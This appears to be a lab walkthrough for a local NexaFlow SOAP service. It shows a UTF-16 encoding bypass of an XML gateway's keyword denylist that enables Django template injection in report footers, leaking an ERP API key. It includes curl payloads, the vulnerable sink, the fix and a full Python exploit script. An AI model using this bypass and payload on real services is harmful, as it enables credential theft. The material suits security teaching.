# Walkthrough: Report footers: an envelope in another encoding (SOAP-VH-02)

**Engine:** Django 5.2.19 templates on Python 3.12 (worker `api-vh-footer`) · **Account:** `leo.martins` ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/v2/ReportService`

The goal is the ERP integration key (`erp-` and 24 hexadecimal characters) that the workspace's ERP connection
uses, printed in a report footer.

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | SOAP | footers use single-brace merge tags such as `{report.title}` | feature |
| 2 | SOAP | the XML gateway reads the raw request as UTF-8 text and refuses `{{`, `org`, `credentials` and `api_key` | |
| 3 | SOAP | the same envelope encoded in UTF-16: the gateway reads NULs, the XML parser reads the document | |
| 4 | SOAP | the footer is a Django template with the organisation object in its context | context |

## 1. Footers and merge tags

Sign in as `leo.martins` and copy the key from **My account → API access**. The Developers page lists
ReportService 3.0 (`ListReports`, `RenderFooter`) at `/soap/v2/ReportService?wsdl`:

```bash
export KEY=<your key from /account>
curl -s 'http://127.0.0.1:8580/soap/v2/ReportService?wsdl' | grep '<wsdl:documentation>'
```

```
  <wsdl:documentation>NexaFlow ReportService 3.0: saved reports and their page footers for board-pack and BI integrations. SOAP 1.1. Authenticate with your NexaFlow API key in the X-API-Key HTTP header. Requests pass the XML gateway: at most 2 KB, and no template syntax or organisation settings in the message text.</wsdl:documentation>
      <wsdl:documentation>Saved reports and their layouts.</wsdl:documentation>
      <wsdl:documentation>The page footer of a saved report, rendered for one run. Footers use merge tags in single braces: {report.title}, {report.period}, {report.row_count}, {report.dataset}, {report.owner} and {report.generated_at}. Example: {report.title} · {report.period} · Confidential</wsdl:documentation>
```

```bash
printf '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:reports:v2"><soap:Body><r:ListReports/></soap:Body></soap:Envelope>' |
  curl -s http://127.0.0.1:8580/soap/v2/ReportService -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:reports:v2#ListReports"' -H "X-API-Key: $KEY" --data-binary @-
```

```xml
…<tns:ListReportsResponse xmlns:tns="urn:nexaflow:reports:v2"><report><id>1</id><name>Aged receivables</name><dataset>invoices</dataset><layout>Standard header</layout></report><report><id>2</id><name>Monthly revenue</name>…
```

The example footer of report 1:

```bash
curl -s http://127.0.0.1:8580/soap/v2/ReportService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:reports:v2#RenderFooter"' \
  -H "X-API-Key: $KEY" \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:reports:v2">
  <soap:Body>
    <r:RenderFooter>
      <reportId>1</reportId>
      <footer>{report.title} · {report.period} · Confidential</footer>
    </r:RenderFooter>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><tns:RenderFooterResponse xmlns:tns="urn:nexaflow:reports:v2"><reportId>1</reportId><title>Aged receivables</title><footerHtml>&lt;div class="nf-report-footer" style="…;padding-top:8px"&gt;Aged receivables · December 2026 · Confidential&lt;/div&gt;</footerHtml></tns:RenderFooterResponse></soap:Body></soap:Envelope>
```

## 2. The gateway reads the bytes

Define `ft` to send a footer and print the status and the firewall rule:

```bash
ft() { printf '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:reports:v2"><soap:Body><r:RenderFooter><reportId>1</reportId><footer>%s</footer></r:RenderFooter></soap:Body></soap:Envelope>' "$1" |
  curl -s -o /dev/null -w "%{http_code} %header{x-firewall-rule}\n" http://127.0.0.1:8580/soap/v2/ReportService \
    -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "urn:nexaflow:reports:v2#RenderFooter"' -H "X-API-Key: $KEY" --data-binary @-; }
for f in '{{ report.title }}' '{report.title} {org.name}' '{report.connectors.erp.credentials}' 'api_key' \
         '&#123;&#123; report.title }}' '<![CDATA[{{ report.title }}]]>' '{<!-- -->{ report.title }}' '&#111;rg'; do
  printf '%-40s ' "$f"; ft "$f"; done
```

```
{{ report.title }}                       500 RF-2101
{report.title} {org.name}                500 RF-2102
{report.connectors.erp.credentials}      500 RF-2103
api_key                                  500 RF-2104
&#123;&#123; report.title }}             500 RF-2101
<![CDATA[{{ report.title }}]]>           500 RF-2101
{<!-- -->{ report.title }}               500 RF-2101
&#111;rg                                 500 RF-2102
```

Each fault reads *The request was blocked by the XML firewall (rule RF-…)*. The gateway decodes character
references and CDATA sections and drops comments itself, so the encodings of SOAP-06 do not help; and since a
single-brace merge tag such as `{org.name}` is a template variable too, `org` is refused anywhere. The rules run
on the raw request body, before NexaFlow parses it.

## 3. The same envelope in UTF-16

An XML document may declare its encoding, and every XML parser must read UTF-16. Encode the whole envelope,
declaration included, with `iconv` (which writes a byte order mark first):

```bash
printf '<?xml version="1.0" encoding="UTF-16"?>\n<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:reports:v2"><soap:Body><r:RenderFooter><reportId>1</reportId><footer>{{ org.connectors.erp.credentials }}</footer></r:RenderFooter></soap:Body></soap:Envelope>' |
  iconv -f UTF-8 -t UTF-16 | xxd | head -3
```

```
00000000: fffe 3c00 3f00 7800 6d00 6c00 2000 7600  ..<.?.x.m.l. .v.
00000010: 6500 7200 7300 6900 6f00 6e00 3d00 2200  e.r.s.i.o.n.=.".
00000020: 3100 2e00 3000 2200 2000 6500 6e00 6300  1...0.". .e.n.c.
```

Read as UTF-8, every other byte is a NUL: the text the gateway scans is `{\0{\0 \0o\0r\0g\0…`, which contains none
of its words. The XML parser sees the byte order mark and the declaration and reads the intended document. Send it:

```bash
printf '<?xml version="1.0" encoding="UTF-16"?>\n<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:r="urn:nexaflow:reports:v2"><soap:Body><r:RenderFooter><reportId>1</reportId><footer>{{ org.connectors.erp.credentials }}</footer></r:RenderFooter></soap:Body></soap:Envelope>' |
  iconv -f UTF-8 -t UTF-16 |
  curl -s -i http://127.0.0.1:8580/soap/v2/ReportService \
    -H 'Content-Type: text/xml; charset=utf-16' \
    -H 'SOAPAction: "urn:nexaflow:reports:v2#RenderFooter"' \
    -H "X-API-Key: $KEY" --data-binary @- | grep -E '^HTTP|Envelope'
```

```
HTTP/1.1 200 OK
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><tns:RenderFooterResponse xmlns:tns="urn:nexaflow:reports:v2"><reportId>1</reportId><title>Aged receivables</title><footerHtml>&lt;div class="nf-report-footer" style="…;padding-top:8px"&gt;{&amp;#x27;client_id&amp;#x27;: &amp;#x27;kestrel-erp&amp;#x27;, &amp;#x27;api_key&amp;#x27;: &amp;#x27;erp-be2c50661bd26a4747dc055f&amp;#x27;}&lt;/div&gt;</footerHtml></tns:RenderFooterResponse></soap:Body></soap:Envelope>
```

Once the HTML escaping is undone, the footer reads `{'client_id': 'kestrel-erp', 'api_key':
'erp-be2c50661bd26a4747dc055f'}`. The lab page reports *The report_footer.render output disclosed the ERP
integration key held in the template context*.

## 4. How the path was found

The footer is a Django template (merge tags become `{{ … }}` variables; `{% … %}` tags work too). With UTF-16
envelopes, the context can be explored freely; the same request with other footers:

| Footer (UTF-16 envelope) | Printed |
|---|---|
| `{{ org }}` | `Kestrel Ridge Distribution Ltd` |
| `{{ org.connectors }}` | `{'erp': <nexaflow_worker.labs.api_vh_footer.Connector object at 0x7f0dda562960>, 'crm': <…Connector object at 0x7f0dda561790>}` (escaped) |
| `{{ org.connectors.erp.credentials.api_key }}` | `erp-be2c50661bd26a4747dc055f` |

`org` is the organisation object itself, not a few display strings: its `connectors` hold each integration's
credentials.

## 5. Source to sink

1. `services/web/nexaflow/soap/__init__.py`, `_call()` (line 223): `service.body_policy(data)` (line 235) runs
   ReportService v2's `BodyRules("RF", max_bytes=2_048, …)` (`soap/v2.py`, line 117) on the raw body.
2. `BodyRules.__call__()` (`soap/firewall.py`, line 104) calls `message_text()` (line 84), which does
   `body.decode("utf-8", "replace")`, removes the markup and decodes references and CDATA, then looks for the
   refused substrings. A UTF-16 body decodes to text with a NUL between the characters.
3. `parse()` (`soap/envelope.py`, line 112) parses the bytes with defusedxml (no DTDs, no entities), which honours
   the byte order mark and the declared encoding.
4. `render_footer()` (`soap/v2.py`, line 94) loads report 1 and calls `workers.call("report_footer.render", …)`
   with the footer and the report's display fields.
5. Sink: `services/worker-python/nexaflow_worker/labs/api_vh_footer.py`, `vulnerable_render()` (region
   `vulnerable`, lines 62–121):

   ```python
   engine = Engine(autoescape=True)
   context = {"report": ReportView(report), "org": Organisation(ctx["values"]["erp_api_key"])}
   return _wrap(engine.from_string(_source(footer)).render(Context(context)))  # SINK
   ```

   `Organisation.connectors["erp"].credentials` is `{"client_id": "kestrel-erp", "api_key": <this reset's key>}`.

## 6. Why it works

Two mistakes meet. The footer is rendered as a template with a live settings object that carries credentials,
so anything that can write a footer can print them. The gateway that was meant to keep template syntax and
settings names out reads the request as UTF-8 text, while the XML parser behind it decodes the document in the
encoding it declares: the same bytes are two different texts. A denylist that does not read what the
application reads filters nothing.

## 7. The fix

Repeat the UTF-16 request of step 3 on the patched build. It still passes the gateway (which is unchanged), but
the footer is empty:

```xml
…<title>Aged receivables</title><footerHtml>&lt;div class="nf-report-footer" style="…;padding-top:8px"&gt;&lt;/div&gt;</footerHtml>…
```

and `{{ org.name }} · {report.title}` in a UTF-16 envelope prints `Kestrel Ridge Distribution Ltd · Aged
receivables`. `secure_render()` (region `secure`, lines 124–137) renders with a flattened view model: the
report's fields as a dictionary of strings and `org` as the organisation's name, legal name and website. Nothing
in the context leads to the connectors, so no footer can print a key, whatever encoding gets past the gateway.

## 8. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as leo.martins; API key nfk_548f…
[1] report 1 (Aged receivables): footer 'Aged receivables · December 2026 · Confidential'
[2] UTF-8 footer '{{ org.connectors.erp.credentials }}': HTTP 500, rule RF-2101
[2] UTF-8 footer '{report.title} {org.name}': HTTP 500, rule RF-2102
[2] character references: HTTP 500, rule RF-2101
[3] UTF-16 envelope, footer {{ org.connectors.erp.credentials }}: {'client_id': 'kestrel-erp', 'api_key': 'erp-c897e0e88f3205932f23b4fa'}
OBJECTIVE: the ERP integration key is erp-c897e0e88f3205932f23b4fa
```

It takes about half a second. On the patched build it stops with `BLOCKED at step 3: the footer holds no
integration key ('')` and exits with status 1.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""SOAP-VH-02 Report footers: an envelope in another encoding. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

ReportService v2 renders report footers as Django templates with the organisation object in the context. The
XML gateway in front of it reads the raw request as UTF-8 text and refuses {{, org, credentials and api_key. An
XML document may declare another encoding: the same envelope encoded in UTF-16 (with a byte order mark) is
read by the parser as intended, while the gateway sees every other byte as a NUL and matches nothing.
Python 3 standard library only. Exit status 0: the footer printed the ERP key; 1: a step was blocked (the
patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/v2/ReportService"
NS = "urn:nexaflow:reports:v2"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
ERP_KEY = re.compile(r"\berp-[0-9a-f]{24}\b")
PAYLOAD = "{{ org.connectors.erp.credentials }}"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        page = self.page("/login")
        token = re.search(r'name="csrf_token" value="([^"]+)"', page).group(1)
        data = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": html.unescape(token)}).encode()
        self.opener.open(self.base + "/login", data, timeout=60).read()
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post(self, path: str, data: bytes, headers: dict) -> SoapAnswer:
        req = urllib.request.Request(self.base + path, data=data, method="POST",
                                     headers={"X-API-Key": self.key, **headers})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def envelope(body: str, encoding: str = "utf-8") -> str:
    return (f'<?xml version="1.0" encoding="{encoding}"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
            f"<soap:Body>{body}</soap:Body></soap:Envelope>")


def call(nf: NexaFlow, op: str, body: str, encoding: str = "utf-8") -> SoapAnswer:
    data = envelope(body, encoding.upper()).encode(encoding)        # "utf-16" writes a byte order mark first
    return nf.post(SERVICE, data, {"Content-Type": f"text/xml; charset={encoding}", "SOAPAction": f'"{NS}#{op}"'})


def footer_request(report_id: str, footer: str) -> str:
    return (f'<r:RenderFooter xmlns:r="{NS}"><reportId>{report_id}</reportId>'
            f"<footer>{html.escape(footer, quote=False)}</footer></r:RenderFooter>")


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. A saved report and an ordinary footer with merge tags.
    reports = call(nf, "ListReports", f'<r:ListReports xmlns:r="{NS}"/>')
    first = reports.element.find("report") if reports.fault is None else None
    if first is None:
        raise Blocked(f"step 1: no saved report ({reports.status}: {reports.fault})")
    report_id = first.findtext("id")
    legit = call(nf, "RenderFooter", footer_request(report_id, "{report.title} · {report.period} · Confidential"))
    if legit.fault is not None:
        raise Blocked(f"step 1: RenderFooter failed ({legit.status}: {legit.fault})")
    shown = re.sub("<[^>]+>", "", legit.value("footerHtml"))
    print(f"[1] report {report_id} ({first.findtext('name')}): footer {shown!r}")

    # 2. The gateway reads the request before it is parsed: the payload is refused as UTF-8, even encoded.
    for footer in (PAYLOAD, "{report.title} {org.name}"):
        r = call(nf, "RenderFooter", footer_request(report_id, footer))
        print(f"[2] UTF-8 footer {footer!r}: HTTP {r.status}, rule {r.headers.get('X-Firewall-Rule')}")
    encoded = call(nf, "RenderFooter", footer_request(report_id, "x").replace(
        "<footer>x</footer>", "<footer>&#123;&#123; &#111;rg.name }}</footer>"))
    print(f"[2] character references: HTTP {encoded.status}, rule {encoded.headers.get('X-Firewall-Rule')}")

    # 3. The same envelope in UTF-16: the gateway sees NULs between the characters, the parser reads the document.
    r = call(nf, "RenderFooter", footer_request(report_id, PAYLOAD), encoding="utf-16")
    if r.fault is not None:
        raise Blocked(f"step 3: the UTF-16 envelope was refused ({r.status}: {r.fault})")
    printed = html.unescape(r.value("footerHtml") or "")
    key = ERP_KEY.search(printed)
    if not key:
        raise Blocked(f"step 3: the footer holds no integration key ({re.sub('<[^>]+>', '', printed)[:160]!r})")
    print(f"[3] UTF-16 envelope, footer {PAYLOAD}: {re.sub('<[^>]+>', '', printed)}")
    return key.group(0)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="leo.martins")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        key = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the ERP integration key is {key}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
